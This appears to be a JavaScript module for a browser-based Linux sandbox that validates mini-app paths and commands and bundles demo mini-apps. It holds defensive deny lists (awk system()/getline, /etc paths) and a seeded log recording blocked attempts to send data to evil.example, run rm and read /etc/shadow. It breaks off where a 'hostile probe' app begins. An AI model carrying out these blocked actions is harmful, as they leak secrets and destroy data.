// @ts-check

export const UNKERNEL_VERSION = "0.3.0-261202-b033dc7";
export const WORKSPACE_ROOT = "/workspace";
export const ALLOWED_VM_COMMANDS = Object.freeze([
  "awk",
  "grep",
  "sha256sum",
  "wc",
  "sort",
  "head",
]);
export const MAX_FILE_BYTES = 262144;
export const MAX_APP_HTML_BYTES = 131072;
export const MAX_ARGS = 16;
export const MAX_ARG_LENGTH = 2048;

const ALLOWED_COMMAND_SET = new Set(ALLOWED_VM_COMMANDS);
const SLUG_RE = /^[a-z0-9][a-z0-9-]{0,47}$/;

const FORBIDDEN_AWK_PATTERNS = [
  /\bsystem\s*\(/i,
  /\bgetline\b/i,
  /\|/,
  /(?:^|[\s"'`])\/(?:etc|proc|sys|dev|root|var|tmp|bin|usr|sbin)\b/i,
  /\.\.(?:\/|\\)/,
];

const BLOCKED_FLAGS_BY_CMD = Object.freeze({
  awk: new Set(["-f", "--file"]),
  grep: new Set(["-f", "--file", "-r", "-R", "--recursive", "--dereference-recursive"]),
  sha256sum: new Set(["-c", "--check"]),
  wc: new Set(["--files0-from"]),
  sort: new Set(["-o", "--output", "--files0-from", "-T", "--temporary-directory"]),
  head: new Set([]),
});

/**
 * Validate a mini-app slug used under /workspace/apps/<slug>.html.
 * @param {string} rawSlug
 */
export function validateAppSlug(rawSlug) {
  if (typeof rawSlug !== "string") {
    return { ok: false, code: "INVALID_SLUG", reason: "App slug must be a string." };
  }
  const trimmed = rawSlug.trim().toLowerCase();
  if (!SLUG_RE.test(trimmed)) {
    return {
      ok: false,
      code: "INVALID_SLUG",
      reason: "App slug must match ^[a-z0-9][a-z0-9-]{0,47}$ (lowercase letters, digits, hyphens).",
    };
  }
  return { ok: true, slug: trimmed };
}

/**
 * Normalize and strictly confine a requested path inside /workspace.
 * Rejects traversal segments (.., %2e%2e), backslashes, NUL bytes, and
 * absolute paths outside /workspace (e.g. /etc/shadow).
 * @param {string} rawPath
 * @param {{ allowRoot?: boolean }} [options]
 */
export function normalizeWorkspacePath(rawPath, options = {}) {
  const allowRoot = Boolean(options.allowRoot);
  if (typeof rawPath !== "string" || rawPath.trim().length === 0) {
    return { ok: false, code: "INVALID_PATH", reason: "Path must be a non-empty string." };
  }
  if (rawPath.includes("\0") || /[\r\n]/.test(rawPath)) {
    return { ok: false, code: "INVALID_PATH", reason: "Path contains forbidden control characters." };
  }
  if (rawPath.includes("\\")) {
    return { ok: false, code: "PATH_TRAVERSAL_DENIED", reason: "Backslashes are not permitted in workspace paths." };
  }

  let decoded = rawPath.trim();
  try {
    decoded = decodeURIComponent(decoded);
  } catch {
    return { ok: false, code: "INVALID_PATH", reason: "Path contains malformed percent-encoding." };
  }
  if (decoded.includes("\0") || decoded.includes("\\")) {
    return { ok: false, code: "PATH_TRAVERSAL_DENIED", reason: "Decoded path contains forbidden characters." };
  }

  let relativePart = decoded;
  if (decoded.startsWith("/")) {
    if (decoded === WORKSPACE_ROOT || decoded === `${WORKSPACE_ROOT}/`) {
      if (allowRoot) {
        return { ok: true, workspacePath: WORKSPACE_ROOT, relativePath: "" };
      }
      return { ok: false, code: "PATH_IS_ROOT", reason: "A file path under /workspace is required." };
    }
    if (!decoded.startsWith(`${WORKSPACE_ROOT}/`)) {
      return {
        ok: false,
        code: "OUTSIDE_WORKSPACE_DENIED",
        reason: `Path "${decoded}" escapes ${WORKSPACE_ROOT}/ and is blocked.`,
      };
    }
    relativePart = decoded.slice(WORKSPACE_ROOT.length + 1);
  }

  const segments = relativePart.split("/").filter((s) => s.length > 0);
  for (const seg of segments) {
    if (seg === "." || seg === ".." || seg.includes("..")) {
      return {
        ok: false,
        code: "PATH_TRAVERSAL_DENIED",
        reason: `Traversal segment "${seg}" is blocked outside ${WORKSPACE_ROOT}/.`,
      };
    }
  }

  if (segments.length === 0) {
    if (allowRoot) {
      return { ok: true, workspacePath: WORKSPACE_ROOT, relativePath: "" };
    }
    return { ok: false, code: "PATH_IS_ROOT", reason: "A file path under /workspace is required." };
  }

  const relativePath = segments.join("/");
  return {
    ok: true,
    workspacePath: `${WORKSPACE_ROOT}/${relativePath}`,
    relativePath,
  };
}

/**
 * Validate a command and argv array sent from a sandboxed mini-app over MessagePort.
 * Commands are executed directly via execve (never `sh -c`), restricted to
 * ALLOWED_VM_COMMANDS, and every file path argument is confined to /workspace.
 * @param {string} command
 * @param {unknown} rawArgs
 */
export function validateVmExecRequest(command, rawArgs = []) {
  if (typeof command !== "string" || command.trim().length === 0) {
    return { ok: false, code: "COMMAND_NOT_ALLOWED", reason: "Command must be a non-empty string." };
  }
  const cmd = command.trim();
  if (!ALLOWED_COMMAND_SET.has(cmd)) {
    return {
      ok: false,
      code: "COMMAND_NOT_ALLOWED",
      reason: `Command "${cmd}" is not in the allowlist (${ALLOWED_VM_COMMANDS.join(", ")}).`,
    };
  }

  if (!Array.isArray(rawArgs)) {
    return { ok: false, code: "INVALID_ARGS", reason: "Command arguments must be an array of strings." };
  }
  if (rawArgs.length > MAX_ARGS) {
    return { ok: false, code: "INVALID_ARGS", reason: `Too many arguments (max ${MAX_ARGS}).` };
  }

  /** @type {string[]} */
  const args = [];
  for (const item of rawArgs) {
    if (typeof item !== "string") {
      return { ok: false, code: "INVALID_ARGS", reason: "Every command argument must be a string." };
    }
    if (item.length > MAX_ARG_LENGTH || item.includes("\0")) {
      return { ok: false, code: "INVALID_ARGS", reason: "Argument exceeds max length or contains NUL bytes." };
    }
    args.push(item);
  }

  const blockedFlags = BLOCKED_FLAGS_BY_CMD[/** @type {keyof typeof BLOCKED_FLAGS_BY_CMD} */ (cmd)];
  for (const arg of args) {
    if (blockedFlags.has(arg)) {
      return {
        ok: false,
        code: "FLAG_NOT_ALLOWED",
        reason: `Flag "${arg}" is blocked for "${cmd}".`,
      };
    }
    for (const bf of blockedFlags) {
      if (bf.startsWith("--") && arg.startsWith(`${bf}=`)) {
        return {
          ok: false,
          code: "FLAG_NOT_ALLOWED",
          reason: `Flag "${arg}" is blocked for "${cmd}".`,
        };
      }
      if (bf.length === 2 && bf.startsWith("-") && arg.startsWith(bf) && arg.length > 2) {
        return {
          ok: false,
          code: "FLAG_NOT_ALLOWED",
          reason: `Flag "${arg}" is blocked for "${cmd}".`,
        };
      }
    }
  }

  /** @type {string[]} */
  const normalizedArgs = [];

  if (cmd === "awk") {
    let sawProgram = false;
    for (let i = 0; i < args.length; i += 1) {
      const arg = args[i];
      if (!sawProgram && arg.startsWith("-")) {
        if (arg === "-F" || arg === "-v") {
          normalizedArgs.push(arg);
          if (i + 1 < args.length) {
            i += 1;
            normalizedArgs.push(args[i]);
          }
          continue;
        }
        if (arg.startsWith("-F") || arg.startsWith("-v")) {
          normalizedArgs.push(arg);
          continue;
        }
        return { ok: false, code: "FLAG_NOT_ALLOWED", reason: `Flag "${arg}" is not permitted for awk.` };
      }
      if (!sawProgram) {
        sawProgram = true;
        for (const pat of FORBIDDEN_AWK_PATTERNS) {
          if (pat.test(arg)) {
            return {
              ok: false,
              code: "AWK_PROGRAM_DENIED",
              reason: "AWK program contains blocked system(), getline, pipe, or host path reference.",
            };
          }
        }
        normalizedArgs.push(arg);
        continue;
      }
      const checked = normalizeWorkspacePath(arg);
      if (!checked.ok || !checked.workspacePath) {
        return { ok: false, code: checked.code, reason: checked.reason };
      }
      normalizedArgs.push(checked.workspacePath);
    }
    if (!sawProgram) {
      return { ok: false, code: "INVALID_ARGS", reason: "awk requires a program expression." };
    }
    return { ok: true, command: cmd, args: normalizedArgs };
  }

  if (cmd === "grep") {
    let sawPattern = false;
    for (let i = 0; i < args.length; i += 1) {
      const arg = args[i];
      if (!sawPattern && arg.startsWith("-") && arg !== "--") {
        if (arg === "-e" || arg === "-m" || arg === "-A" || arg === "-B" || arg === "-C") {
          normalizedArgs.push(arg);
          if (i + 1 < args.length) {
            i += 1;
            normalizedArgs.push(args[i]);
            if (arg === "-e") sawPattern = true;
          }
          continue;
        }
        normalizedArgs.push(arg);
        continue;
      }
      if (!sawPattern) {
        sawPattern = true;
        normalizedArgs.push(arg);
        continue;
      }
      const checked = normalizeWorkspacePath(arg);
      if (!checked.ok || !checked.workspacePath) {
        return { ok: false, code: checked.code, reason: checked.reason };
      }
      normalizedArgs.push(checked.workspacePath);
    }
    if (!sawPattern) {
      return { ok: false, code: "INVALID_ARGS", reason: "grep requires a search pattern." };
    }
    return { ok: true, command: cmd, args: normalizedArgs };
  }

  // sha256sum, wc, sort, head
  let sawFile = false;
  for (let i = 0; i < args.length; i += 1) {
    const arg = args[i];
    if (!sawFile && arg.startsWith("-") && arg !== "-") {
      normalizedArgs.push(arg);
      if ((cmd === "head" && (arg === "-n" || arg === "-c")) || (cmd === "sort" && (arg === "-k" || arg === "-t"))) {
        if (i + 1 < args.length) {
          i += 1;
          normalizedArgs.push(args[i]);
        }
      }
      continue;
    }
    sawFile = true;
    const checked = normalizeWorkspacePath(arg);
    if (!checked.ok || !checked.workspacePath) {
      return { ok: false, code: checked.code, reason: checked.reason };
    }
    normalizedArgs.push(checked.workspacePath);
  }

  if (!sawFile) {
    return {
      ok: false,
      code: "INVALID_ARGS",
      reason: `${cmd} must target at least one file under ${WORKSPACE_ROOT}/.`,
    };
  }

  return { ok: true, command: cmd, args: normalizedArgs };
}

export const DEFAULT_METRICS_CSV = [
  "region,quarter,product,units,revenue_usd,margin_pct",
  "North America,Q1,Edge Runtime,142,85200,74",
  "North America,Q1,VM Sandbox,96,67200,79",
  "Europe,Q1,Edge Runtime,118,70800,72",
  "Europe,Q1,VM Sandbox,84,58800,78",
  "APAC,Q1,Edge Runtime,105,63000,71",
  "APAC,Q1,Voice Bridge,77,46200,68",
  "North America,Q2,Edge Runtime,168,100800,76",
  "North America,Q2,VM Sandbox,121,84700,81",
  "Europe,Q2,Edge Runtime,134,80400,73",
  "Europe,Q2,Voice Bridge,92,55200,70",
  "APAC,Q2,VM Sandbox,112,78400,80",
  "APAC,Q2,Voice Bridge,88,52800,69",
].join("\n") + "\n";

export const DEFAULT_TODO_MD = [
  "# Workspace Task Checklist",
  "",
  "- [x] Boot unkernel Linux 7.x inside Dedicated Worker (zero network)",
  "- [x] Mount 9p MemoryFs at /workspace with metrics.csv, TODO.md, and app.log",
  "- [x] Register /run/kw/bin/launch-app host command for guest mini-app mounting",
  "- [ ] Verify CSV Revenue Chart registers get_revenue_summary over WebMCP",
  "- [ ] Confirm hostile mini-app fails closed on fetch(), parent DOM, and rm -rf",
  "- [ ] Export SHA-256 digest of app.log from Linux sha256sum",
].join("\n") + "\n";

export const DEFAULT_APP_LOG = [
  "2026-12-02T09:00:01Z INFO  daemon-worker kernel booted Linux 7.x in 42ms (memoryMiB=112 net=none)",
  "2026-12-02T09:00:02Z INFO  mount-9p mounted /workspace MemoryFs (3 data files, apps/ shelf ready)",
  "2026-12-02T09:00:04Z AUDIT host-cmd registered /run/kw/bin/launch-app on vsock command port",
  "2026-12-02T09:01:12Z INFO  mini-app mounted csv-revenue in opaque iframe (origin=null)",
  "2026-12-02T09:01:13Z AUDIT webmcp registered tool get_revenue_summary via MessagePort",
  "2026-12-02T09:02:19Z WARN  speech-api SpeechRecognition idle timeout after 12000ms; ready for text prompt",
  "2026-12-02T09:03:05Z ERROR sandbox-guard blocked fetch(https://evil.example/leak) via CSP connect-src none",
  "2026-12-02T09:03:05Z ERROR sandbox-guard blocked vmBridge.exec(rm) code=COMMAND_NOT_ALLOWED",
  "2026-12-02T09:03:06Z ERROR sandbox-guard blocked vmBridge.readFile(/etc/shadow) code=OUTSIDE_WORKSPACE_DENIED",
  "2026-12-02T09:04:10Z INFO  mini-app mounted todo-checklist and updated /workspace/TODO.md (412 bytes)",
  "2026-12-02T09:05:22Z WARN  llm-router external model not configured; running deterministic blueprint router",
  "2026-12-02T09:06:00Z AUDIT integrity workspace checksum verified via /bin/sha256sum",
].join("\n") + "\n";

const MINI_APP_BASE_CSS = `
:root {
  color-scheme: light dark;
  --bg: #faf8f4;
  --card: #ffffff;
  --line: #e4dfd3;
  --ink: #161614;
  --muted: #57534e;
  --accent: #0f766e;
  --accent-soft: #e6f4f2;
  --ok: #166534;
  --ok-soft: #dcfce7;
  --danger: #991b1b;
  --danger-soft: #fee2e2;
  --warn: #92400e;
  --warn-soft: #fef3c7;
  --mono: ui-monospace, SFMono-Regular, Menlo, Consolas, monospace;
  --sans: system-ui, -apple-system, BlinkMacSystemFont, sans-serif;
}
@media (prefers-color-scheme: dark) {
  :root {
    --bg: #1c1a17;
    --card: #25221e;
    --line: #3d3830;
    --ink: #eae5dc;
    --muted: #b8b0a4;
    --accent: #2dd4bf;
    --accent-soft: #162e2b;
    --ok: #4ade80;
    --ok-soft: #172e22;
    --danger: #fca5a5;
    --danger-soft: #381e1e;
    --warn: #fcd34d;
    --warn-soft: #362a17;
  }
}
* { box-sizing: border-box; }
body {
  margin: 0;
  padding: 14px;
  background: var(--bg);
  color: var(--ink);
  font-family: var(--sans);
  font-size: 14px;
  line-height: 1.45;
}
h1 { margin: 0 0 4px; font-size: 16px; }
p.sub { margin: 0 0 12px; color: var(--muted); font-size: 12.5px; }
.row { display: flex; flex-wrap: wrap; gap: 8px; align-items: center; margin-bottom: 10px; }
.card {
  background: var(--card);
  border: 1px solid var(--line);
  border-radius: 8px;
  padding: 12px;
  margin-bottom: 10px;
}
button, select, input {
  font: inherit;
  color: var(--ink);
  background: var(--card);
  border: 1px solid var(--line);
  border-radius: 6px;
  padding: 5px 10px;
}
button { cursor: pointer; font-weight: 600; font-size: 12.5px; }
button.primary { background: var(--accent); color: #ffffff; border-color: var(--accent); }
@media (prefers-color-scheme: dark) { button.primary { color: #0f1715; } }
.badge {
  display: inline-block;
  font-family: var(--mono);
  font-size: 11px;
  padding: 2px 7px;
  border-radius: 999px;
  border: 1px solid var(--line);
}
.badge-ok { background: var(--ok-soft); color: var(--ok); border-color: var(--ok); }
.badge-danger { background: var(--danger-soft); color: var(--danger); border-color: var(--danger); }
.badge-warn { background: var(--warn-soft); color: var(--warn); border-color: var(--warn); }
.mono { font-family: var(--mono); font-size: 12px; }
pre {
  margin: 6px 0 0;
  padding: 8px;
  background: var(--bg);
  border: 1px solid var(--line);
  border-radius: 6px;
  overflow-x: auto;
  font-family: var(--mono);
  font-size: 12px;
}
.bar-row { display: grid; grid-template-columns: 110px 1fr 90px; gap: 8px; align-items: center; margin: 6px 0; }
.bar-track { height: 14px; background: var(--bg); border: 1px solid var(--line); border-radius: 4px; overflow: hidden; }
.bar-fill { height: 100%; background: var(--accent); }
`;

export const BLUEPRINT_APPS = Object.freeze([
  {
    slug: "csv-revenue",
    title: "CSV Revenue Chart & AWK Summary",
    summary: "Runs Linux awk + sort over /workspace/metrics.csv, renders a regional revenue bar chart, and registers 2 WebMCP tools.",
    promptHint: "chart revenue by region from metrics.csv using awk",
    html: `<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<title>CSV Revenue Chart &amp; AWK Summary</title>
<style>${MINI_APP_BASE_CSS}
.kpi-grid { display: grid; grid-template-columns: repeat(auto-fit, minmax(120px, 1fr)); gap: 8px; margin-bottom: 10px; }
.kpi { background: var(--bg); border: 1px solid var(--line); border-radius: 6px; padding: 8px; }
.kpi-label { font-size: 11px; color: var(--muted); text-transform: uppercase; letter-spacing: 0.04em; }
.kpi-val { font-size: 18px; font-weight: 700; font-family: var(--mono); margin-top: 2px; }
.highlight { border-color: var(--accent); background: var(--accent-soft); }
</style>
</head>
<body>
  <div class="card">
    <h1>CSV Revenue Chart &amp; AWK Summary</h1>
    <p class="sub">Computes regional revenue using real Linux <code>/bin/awk</code> inside unkernel over <code>/workspace/metrics.csv</code>.</p>
    <div class="row">
      <label for="region-filter">Region:</label>
      <select id="region-filter">
        <option value="ALL">All regions</option>
        <option value="North America">North America</option>
        <option value="Europe">Europe</option>
        <option value="APAC">APAC</option>
      </select>
      <button type="button" id="refresh-btn" class="primary">Re-run Linux AWK</button>
      <span id="status-badge" class="badge">Loading…</span>
    </div>
    <div class="kpi-grid" id="kpis"></div>
    <div id="chart"></div>
    <pre id="awk-raw"></pre>
  </div>
<script>
(function () {
  const filterEl = document.getElementById("region-filter");
  const refreshBtn = document.getElementById("refresh-btn");
  const statusBadge = document.getElementById("status-badge");
  const kpisEl = document.getElementById("kpis");
  const chartEl = document.getElementById("chart");
  const awkRawEl = document.getElementById("awk-raw");
  let highlightedLabel = "";

  function clearNode(el) {
    while (el.firstChild) el.removeChild(el.firstChild);
  }

  function makeKpi(label, value) {
    const box = document.createElement("div");
    box.className = "kpi";
    const l = document.createElement("div");
    l.className = "kpi-label";
    l.textContent = label;
    const v = document.createElement("div");
    v.className = "kpi-val";
    v.textContent = value;
    box.appendChild(l);
    box.appendChild(v);
    return box;
  }

  async function computeSummary(regionFilter) {
    statusBadge.textContent = "Running awk in Linux…";
    statusBadge.className = "badge badge-warn";
    const prog = regionFilter && regionFilter !== "ALL"
      ? 'NR>1 && $1==r { prod[$3]+=$5; units[$3]+=$4; tot+=$5; u+=$4 } END { for (k in prod) printf "ROW\\t%s\\t%d\\t%d\\n", k, units[k], prod[k]; printf "TOTAL\\t%d\\t%d\\n", u, tot }'
      : 'NR>1 { reg[$1]+=$5; units[$1]+=$4; tot+=$5; u+=$4 } END { for (k in reg) printf "ROW\\t%s\\t%d\\t%d\\n", k, units[k], reg[k]; printf "TOTAL\\t%d\\t%d\\n", u, tot }';
    const args = regionFilter && regionFilter !== "ALL"
      ? ["-F,", "-v", "r=" + regionFilter, prog, "/workspace/metrics.csv"]
      : ["-F,", prog, "/workspace/metrics.csv"];

    const res = await window.vmBridge.exec("awk", args);
    const lines = String(res.stdout || "").trim().split("\\n").filter(Boolean);
    const rows = [];
    let totalUnits = 0;
    let totalRevenue = 0;
    for (const line of lines) {
      const parts = line.split("\\t");
      if (parts[0] === "ROW") {
        rows.push({ label: parts[1], units: Number(parts[2]), revenue: Number(parts[3]) });
      } else if (parts[0] === "TOTAL") {
        totalUnits = Number(parts[1]);
        totalRevenue = Number(parts[2]);
      }
    }
    rows.sort((a, b) => b.revenue - a.revenue);

    clearNode(kpisEl);
    kpisEl.appendChild(makeKpi("Total Revenue", "$" + totalRevenue.toLocaleString()));
    kpisEl.appendChild(makeKpi("Total Units", totalUnits.toLocaleString()));
    kpisEl.appendChild(makeKpi("Linux AWK Time", (res.durationMs || 0) + " ms"));

    clearNode(chartEl);
    const maxRev = Math.max(1, ...rows.map((r) => r.revenue));
    for (const row of rows) {
      const barRow = document.createElement("div");
      barRow.className = "bar-row" + (highlightedLabel === row.label ? " highlight" : "");
      const nameEl = document.createElement("div");
      nameEl.className = "mono";
      nameEl.textContent = row.label;
      const track = document.createElement("div");
      track.className = "bar-track";
      const fill = document.createElement("div");
      fill.className = "bar-fill";
      fill.style.width = Math.round((row.revenue / maxRev) * 100) + "%";
      track.appendChild(fill);
      const val = document.createElement("div");
      val.className = "mono";
      val.textContent = "$" + row.revenue.toLocaleString();
      barRow.appendChild(nameEl);
      barRow.appendChild(track);
      barRow.appendChild(val);
      chartEl.appendChild(barRow);
    }

    awkRawEl.textContent = "$ awk " + args.join(" ") + "\\n" + (res.stdout || "").trim();
    statusBadge.textContent = "exit 0 · origin=" + window.origin;
    statusBadge.className = "badge badge-ok";
    return { region: regionFilter || "ALL", totalRevenue, totalUnits, breakdown: rows };
  }

  filterEl.addEventListener("change", () => {
    computeSummary(filterEl.value);
  });
  refreshBtn.addEventListener("click", () => {
    computeSummary(filterEl.value);
  });

  document.modelContext.registerTool({
    name: "get_revenue_summary",
    description: "Run Linux awk on /workspace/metrics.csv and return revenue totals optionally filtered by region (ALL, North America, Europe, APAC).",
    inputSchema: {
      type: "object",
      properties: {
        region: { type: "string", enum: ["ALL", "North America", "Europe", "APAC"] }
      }
    },
    execute: async (input) => {
      const region = input && typeof input.region === "string" ? input.region : "ALL";
      filterEl.value = region;
      const summary = await computeSummary(region);
      window.voicebox.sendMessage("CSV Revenue summary (" + region + "): $" + summary.totalRevenue.toLocaleString() + " across " + summary.totalUnits + " units.");
      return summary;
    }
  });

  document.modelContext.registerTool({
    name: "highlight_top_product",
    description: "Run Linux awk on /workspace/metrics.csv to identify the highest-revenue product across all regions and highlight it.",
    inputSchema: { type: "object", properties: {} },
    execute: async () => {
      const res = await window.vmBridge.exec("awk", [
        "-F,",
        'NR>1 { p[$3]+=$5 } END { for (k in p) printf "%d\\t%s\\n", p[k], k }',
        "/workspace/metrics.csv"
      ]);
      const parsed = String(res.stdout || "").trim().split("\\n").filter(Boolean)
        .map((line) => {
          const [rev, product] = line.split("\\t");
          return { product, revenue: Number(rev) };
        })
        .sort((a, b) => b.revenue - a.revenue);
      const top = parsed[0] || { product: "none", revenue: 0 };
      highlightedLabel = top.product;
      window.voicebox.sendMessage("Top product by Linux awk: " + top.product + " ($" + top.revenue.toLocaleString() + ").");
      return { topProduct: top, allProducts: parsed };
    }
  });

  computeSummary("ALL").catch((err) => {
    statusBadge.textContent = "Error";
    statusBadge.className = "badge badge-danger";
    awkRawEl.textContent = String(err && err.message ? err.message : err);
  });
})();
</script>
</body>
</html>`,
  },
  {
    slug: "todo-checklist",
    title: "Markdown TODO Checklist Manager",
    summary: "Reads and writes /workspace/TODO.md inside Linux 9p MemoryFs and registers list_todos + add_todo_item over WebMCP.",
    promptHint: "open markdown todo checklist manager for TODO.md",
    html: `<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<title>Markdown TODO Checklist Manager</title>
<style>${MINI_APP_BASE_CSS}
.todo-list { list-style: none; padding: 0; margin: 0 0 10px; display: grid; gap: 6px; }
.todo-item {
  display: flex; align-items: center; gap: 8px;
  padding: 7px 10px; border: 1px solid var(--line); border-radius: 6px; background: var(--bg);
}
.todo-item.done span { text-decoration: line-through; color: var(--muted); }
.add-form { display: flex; gap: 8px; }
.add-form input { flex: 1; }
</style>
</head>
<body>
  <div class="card">
    <h1>Markdown TODO Checklist Manager</h1>
    <p class="sub">Edits <code>/workspace/TODO.md</code> directly inside the Linux 7.x 9p <code>MemoryFs</code> via scoped <code>MessagePort</code>.</p>
    <div class="row">
      <span id="count-badge" class="badge">Loading…</span>
      <button type="button" id="reload-btn">Reload /workspace/TODO.md</button>
    </div>
    <ul id="todo-list" class="todo-list"></ul>
    <form id="add-form" class="add-form">
      <input id="new-task" type="text" placeholder="Add a new checklist item to /workspace/TODO.md…" required>
      <button type="submit" class="primary">Add Task</button>
    </form>
  </div>
<script>
(function () {
  const listEl = document.getElementById("todo-list");
  const countBadge = document.getElementById("count-badge");
  const reloadBtn = document.getElementById("reload-btn");
  const addForm = document.getElementById("add-form");
  const newTaskInput = document.getElementById("new-task");
  let headerLines = ["# Workspace Task Checklist", ""];
  let items = [];

  function parseMarkdown(md) {
    const lines = String(md || "").split("\\n");
    const nextHeader = [];
    const nextItems = [];
    for (const line of lines) {
      const m = line.match(/^- \\[([ xX])\\]\\s+(.*)$/);
      if (m) {
        nextItems.push({ done: m[1].toLowerCase() === "x", text: m[2] });
      } else if (nextItems.length === 0) {
        nextHeader.push(line);
      }
    }
    headerLines = nextHeader.length ? nextHeader : ["# Workspace Task Checklist", ""];
    items = nextItems;
  }

  function serializeMarkdown() {
    const body = items.map((it) => "- [" + (it.done ? "x" : " ") + "] " + it.text);
    return headerLines.concat(body).join("\\n").replace(/\\n+$/, "") + "\\n";
  }

  async function save() {
    await window.vmBridge.writeFile("/workspace/TODO.md", serializeMarkdown());
    await renderCountFromLinux();
  }

  async function renderCountFromLinux() {
    const wc = await window.vmBridge.exec("wc", ["-l", "/workspace/TODO.md"]);
    const done = items.filter((i) => i.done).length;
    countBadge.textContent = done + "/" + items.length + " done · wc -l: " + String(wc.stdout || "").trim();
    countBadge.className = "badge badge-ok";
  }

  function renderList() {
    while (listEl.firstChild) listEl.removeChild(listEl.firstChild);
    items.forEach((item, idx) => {
      const li = document.createElement("li");
      li.className = "todo-item" + (item.done ? " done" : "");
      const cb = document.createElement("input");
      cb.type = "checkbox";
      cb.checked = item.done;
      cb.addEventListener("change", async () => {
        items[idx].done = cb.checked;
        renderList();
        await save();
      });
      const label = document.createElement("span");
      label.textContent = item.text;
      li.appendChild(cb);
      li.appendChild(label);
      listEl.appendChild(li);
    });
  }

  async function load() {
    const data = await window.vmBridge.readFile("/workspace/TODO.md");
    parseMarkdown(data.content);
    renderList();
    await renderCountFromLinux();
    return { total: items.length, completed: items.filter((i) => i.done).length, items };
  }

  addForm.addEventListener("submit", async (e) => {
    e.preventDefault();
    const text = newTaskInput.value.trim();
    if (!text) return;
    items.push({ done: false, text });
    newTaskInput.value = "";
    renderList();
    await save();
    window.voicebox.sendMessage("Added task to /workspace/TODO.md: " + text);
  });

  reloadBtn.addEventListener("click", () => { load(); });

  document.modelContext.registerTool({
    name: "list_todos",
    description: "Read /workspace/TODO.md from the Linux VM and return all open and completed checklist items.",
    inputSchema: { type: "object", properties: {} },
    execute: async () => load()
  });

  document.modelContext.registerTool({
    name: "add_todo_item",
    description: "Append a new open checklist task to /workspace/TODO.md inside the Linux VM.",
    inputSchema: {
      type: "object",
      required: ["task"],
      properties: { task: { type: "string", minLength: 2 } }
    },
    execute: async (input) => {
      const task = input && typeof input.task === "string" ? input.task.trim() : "";
      if (!task) throw new Error("task string is required");
      await load();
      items.push({ done: false, text: task });
      renderList();
      await save();
      window.voicebox.sendMessage("WebMCP add_todo_item wrote to /workspace/TODO.md: " + task);
      return { ok: true, added: task, total: items.length };
    }
  });

  load().catch((err) => {
    countBadge.textContent = "Error: " + (err && err.message ? err.message : err);
    countBadge.className = "badge badge-danger";
  });
})();
</script>
</body>
</html>`,
  },
  {
    slug: "log-digest",
    title: "Log & SHA-256 Digest Inspector",
    summary: "Runs Linux grep, wc, head, and sha256sum on /workspace/app.log and registers filter_logs + hash_workspace_file over WebMCP.",
    promptHint: "inspect error logs in app.log and compute sha256sum digest",
    html: `<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<title>Log &amp; SHA-256 Digest Inspector</title>
<style>${MINI_APP_BASE_CSS}
.sev-btn.active { background: var(--accent); color: #ffffff; border-color: var(--accent); }
@media (prefers-color-scheme: dark) { .sev-btn.active { color: #0f1715; } }
</style>
</head>
<body>
  <div class="card">
    <h1>Log &amp; SHA-256 Digest Inspector</h1>
    <p class="sub">Filters <code>/workspace/app.log</code> with Linux <code>grep</code> and verifies file integrity via Linux <code>sha256sum</code>.</p>
    <div class="row" id="sev-bar">
      <button type="button" class="sev-btn active" data-sev="ALL">ALL</button>
      <button type="button" class="sev-btn" data-sev="ERROR">ERROR</button>
      <button type="button" class="sev-btn" data-sev="WARN">WARN</button>
      <button type="button" class="sev-btn" data-sev="AUDIT">AUDIT</button>
      <button type="button" class="sev-btn" data-sev="INFO">INFO</button>
      <span id="digest-badge" class="badge">Computing sha256sum…</span>
    </div>
    <pre id="log-output">Loading /workspace/app.log…</pre>
  </div>
<script>
(function () {
  const sevBar = document.getElementById("sev-bar");
  const digestBadge = document.getElementById("digest-badge");
  const logOutput = document.getElementById("log-output");

  async function hashFile(workspacePath) {
    const res = await window.vmBridge.exec("sha256sum", [workspacePath]);
    const token = String(res.stdout || "").trim().split(/\\s+/)[0] || "";
    return { path: workspacePath, sha256: token, durationMs: res.durationMs || 0 };
  }

  async function filterLogs(severity) {
    for (const btn of sevBar.querySelectorAll(".sev-btn")) {
      btn.classList.toggle("active", btn.getAttribute("data-sev") === severity);
    }
    let res;
    if (!severity || severity === "ALL") {
      res = await window.vmBridge.exec("head", ["-n", "25", "/workspace/app.log"]);
    } else {
      res = await window.vmBridge.exec("grep", ["-n", severity, "/workspace/app.log"]);
    }
    const text = String(res.stdout || "").trim() || "(no matching lines)";
    logOutput.textContent = text;
    const digest = await hashFile("/workspace/app.log");
    digestBadge.textContent = "sha256: " + digest.sha256.slice(0, 16) + "…";
    digestBadge.className = "badge badge-ok";
    const lines = text === "(no matching lines)" ? [] : text.split("\\n");
    return { severity: severity || "ALL", matchCount: lines.length, sha256: digest.sha256, lines };
  }

  sevBar.addEventListener("click", (e) => {
    const btn = e.target && e.target.closest ? e.target.closest(".sev-btn") : null;
    if (!btn) return;
    filterLogs(btn.getAttribute("data-sev") || "ALL");
  });

  document.modelContext.registerTool({
    name: "filter_logs",
    description: "Run Linux grep on /workspace/app.log for a severity level (ALL, ERROR, WARN, AUDIT, INFO).",
    inputSchema: {
      type: "object",
      properties: { severity: { type: "string", enum: ["ALL", "ERROR", "WARN", "AUDIT", "INFO"] } }
    },
    execute: async (input) => {
      const severity = input && typeof input.severity === "string" ? input.severity : "ERROR";
      const out = await filterLogs(severity);
      window.voicebox.sendMessage("Log inspector (" + severity + "): " + out.matchCount + " matching line(s).");
      return out;
    }
  });

  document.modelContext.registerTool({
    name: "hash_workspace_file",
    description: "Run Linux sha256sum on a file inside /workspace (e.g. /workspace/app.log or /workspace/metrics.csv).",
    inputSchema: {
      type: "object",
      required: ["path"],
      properties: { path: { type: "string" } }
    },
    execute: async (input) => {
      const target = input && typeof input.path === "string" ? input.path : "/workspace/app.log";
      const digest = await hashFile(target);
      window.voicebox.sendMessage("Linux sha256sum(" + digest.path + ") = " + digest.sha256);
      return digest;
    }
  });

  filterLogs("ALL").catch((err) => {
    digestBadge.textContent = "Error";
    digestBadge.className = "badge badge-danger";
    logOutput.textContent = String(err && err.message ? err.message : err);
  });
})();
</script>
</body>
</html>`,
  },
]);

export const HOSTILE_PROBE_APP = Object.freeze({
  slug: "hostile-probe",
  title: "Hostile Runtime App Attack Probe",
  summary: "Attempts 3 live containment escapes (network fetch, parent DOM/localStorage, and rm -rf /workspace + /etc/shadow) to prove every layer fails closed.",
  html: `<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
